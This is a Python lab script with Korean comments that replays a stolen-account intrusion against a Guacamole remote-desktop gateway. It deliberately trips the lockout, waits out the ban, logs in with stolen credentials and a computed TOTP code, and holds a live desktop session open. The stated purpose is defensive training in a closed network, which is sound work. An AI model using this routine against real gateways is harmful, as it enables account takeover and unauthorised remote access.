"""훔친 계정 침입 재현(attacker 쪽, 이미지에 담긴 정해진 스크립트). 닫힌 실습망 안에서만, 방어 교육용 재현이다.

    python3 breach.py run    # 밖에서 비밀번호 열두 번 틀리고, 막힘이 풀리면 훔친 계정으로 TOTP 까지 거쳐 로그인,
                             #   데스크톱 연결을 실제로 열어 둔다(사람이 화면을 연 것처럼 3초마다 nop). 데스크톱 쪽은 로그인하면 탐색이 돈다
    python3 breach.py end    # 연결을 닫고 로그아웃한다. 돌던 run 을 멈춘다. 몇 번 해도 안전하다

acts.py(상자 틀의 부탁)가 attacker 상자의 `breach`·`breach-end` 일로 부른다. 값은 환경 변수와 볼륨으로만 받는다:
  REMOTE(게이트웨이 주소) CREDS(훔친 자격 파일 경로) HOLD_SEC BAN_WAIT
비밀번호·TOTP 씨앗은 CREDS 파일에서만 읽는다(명령줄·로그에 두지 않는다). 2단계 인증 번호는 같은 것을 두 번 쓰면 거절되므로 새 구간에 맞춰 쓴다.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import os
import re
import signal
import ssl
import struct
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

REMOTE = os.environ.get("REMOTE", "10.90.15.80")
BASE = f"https://{REMOTE}"
CTX = ssl._create_unverified_context()  # 공격자는 자체 서명 인증서를 따지지 않는다
HOLD_SEC = float(os.environ.get("HOLD_SEC") or 120)
BAN_WAIT = float(os.environ.get("BAN_WAIT") or 18)  # 다섯 번 틀린 주소를 15초 막는다. 풀릴 때까지 기다린다
PIDFILE, TOKFILE = "/tmp/breach.pid", "/tmp/breach.token"
SYNC = re.compile(rb"4\.sync,(\d+)\.(\d+)")
STOP = threading.Event()


def creds() -> dict[str, str]:
    out: dict[str, str] = {}
    with open(os.environ.get("CREDS", "/run/breach-creds/creds.env"), encoding="ascii") as f:
        for line in f:
            k, _, v = line.strip().partition("=")
            if k:
                out[k] = v
    return out


def totp(secret: str, at: float | None = None) -> str:
    key = base64.b32decode(secret + "=" * (-len(secret) % 8))
    digest = hmac.new(key, struct.pack(">Q", int(at or time.time()) // 30), hashlib.sha1).digest()
    o = digest[-1] & 0x0F
    return f"{(struct.unpack('>I', digest[o:o + 4])[0] & 0x7FFFFFFF) % 1_000_000:06d}"


def call(path: str, data: bytes | None = None, headers: dict | None = None, method: str | None = None, timeout: int = 20):
    return urllib.request.urlopen(urllib.request.Request(BASE + path, data=data, headers=headers or {}, method=method), timeout=timeout, context=CTX)


def token(form: dict) -> tuple[int, str]:
    try:
        with call("/api/tokens", urllib.parse.urlencode(form).encode()) as res:
            return res.status, res.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()
    except OSError as e:
        return 0, type(e).__name__


def run() -> int:
    signal.signal(signal.SIGTERM, lambda *_: STOP.set())
    with open(PIDFILE, "w") as f:
        f.write(str(os.getpid()))
    c = creds()
    user, pw, seed = c["GUAC_USER"], c["GUAC_PASSWORD"], c["TOTP_SECRET"]

    for i in range(12):  # 밖에서 비밀번호를 열두 번 틀린다(다섯 번째부터 게이트웨이가 주소를 막는다)
        token({"username": user, "password": f"guess{i}"})
    print(f"wrong x12 (banned), waiting {BAN_WAIT}s", flush=True)
    for _ in range(int(BAN_WAIT)):
        if STOP.is_set():
            return 0
        time.sleep(1)

    time.sleep(30 - time.time() % 30 + 1)  # 새 TOTP 구간의 번호를 쓴다(같은 번호 재사용은 거절된다)
    status, body = token({"username": user, "password": pw, "guac-totp": totp(seed)})
    tok = json.loads(body).get("authToken") if status == 200 and body.startswith("{") else None
    print(f"LOGIN {status}", flush=True)
    if not tok:
        return 2
    open(TOKFILE, "w").write(tok)

    with call(f"/api/session/data/postgresql/connections?token={tok}") as res:
        cid = next(iter(json.load(res)))
    form = {"token": tok, "GUAC_DATA_SOURCE": "postgresql", "GUAC_ID": cid, "GUAC_TYPE": "c",
            "GUAC_WIDTH": "1024", "GUAC_HEIGHT": "768", "GUAC_DPI": "96", "GUAC_IMAGE": "image/png"}
    with call("/tunnel?connect", urllib.parse.urlencode(form).encode()) as res:
        tid = res.read().decode()
        hdr = {"Guacamole-Tunnel-Token": res.headers.get("Guacamole-Tunnel-Token", tid)}

    def write(text: bytes) -> None:
        try:
            call(f"/tunnel?write:{tid}", text, hdr, timeout=15).close()
        except OSError:
            STOP.set()

    connected = threading.Event()

    def reader() -> None:
        n = 0
        while not STOP.is_set():
            try:
                with call(f"/tunnel?read:{tid}:{n}", None, hdr, timeout=30) as res:
                    tail = b""
                    while not STOP.is_set():
                        chunk = res.read1(65536)
                        if not chunk:
                            break
                        if b"3.img" in chunk:
                            connected.set()
                        tail = (tail + chunk)[-8192:]
                        for m in SYNC.finditer(tail):
                            write(b"4.sync," + m.group(1) + b"." + m.group(2) + b";")
                        if b"5.error" in chunk:
                            STOP.set()
            except OSError:
                if not STOP.is_set():
                    time.sleep(1)
            n += 1

    threading.Thread(target=reader, daemon=True).start()
    end = time.time() + HOLD_SEC
    said = False
    while not STOP.is_set() and time.time() < end:
        write(b"3.nop;")
        if connected.is_set() and not said:
            said = True
            print("CONNECTED", flush=True)  # 데스크톱 연결이 실제로 열렸다. 데스크톱 쪽에서 그 계정의 탐색이 돈다
        STOP.wait(3)
    close(tid, hdr, tok)
    print("CLOSED", flush=True)
    return 0


def close(tid: str | None, hdr: dict | None, tok: str | None) -> None:
    try:
        if tid and hdr:
            call(f"/tunnel?write:{tid}", b"10.disconnect;", hdr, timeout=10).close()
        if tok:
            call(f"/api/session/tokens/{tok}", method="DELETE", timeout=10).close()
    except OSError:
        pass
    for p in (PIDFILE, TOKFILE):
        try:
            os.unlink(p)
        except OSError:
            pass


def end() -> int:
    """돌던 run 에 멈추라고 알린다(그러면 run 이 연결을 닫고 로그아웃한다). run 이 없어도 남은 토큰을 지운다. 몇 번 해도 안전하다."""
    try:
        pid = int(open(PIDFILE).read().strip())
        os.kill(pid, signal.SIGTERM)
        for _ in range(12):
            if not os.path.exists(PIDFILE):
                break
            time.sleep(1)
    except (OSError, ValueError):
        pass
    try:
        tok = open(TOKFILE).read().strip()
        close(None, None, tok)
    except OSError:
        pass
    print("END", flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(end() if sys.argv[1:2] == ["end"] else run())
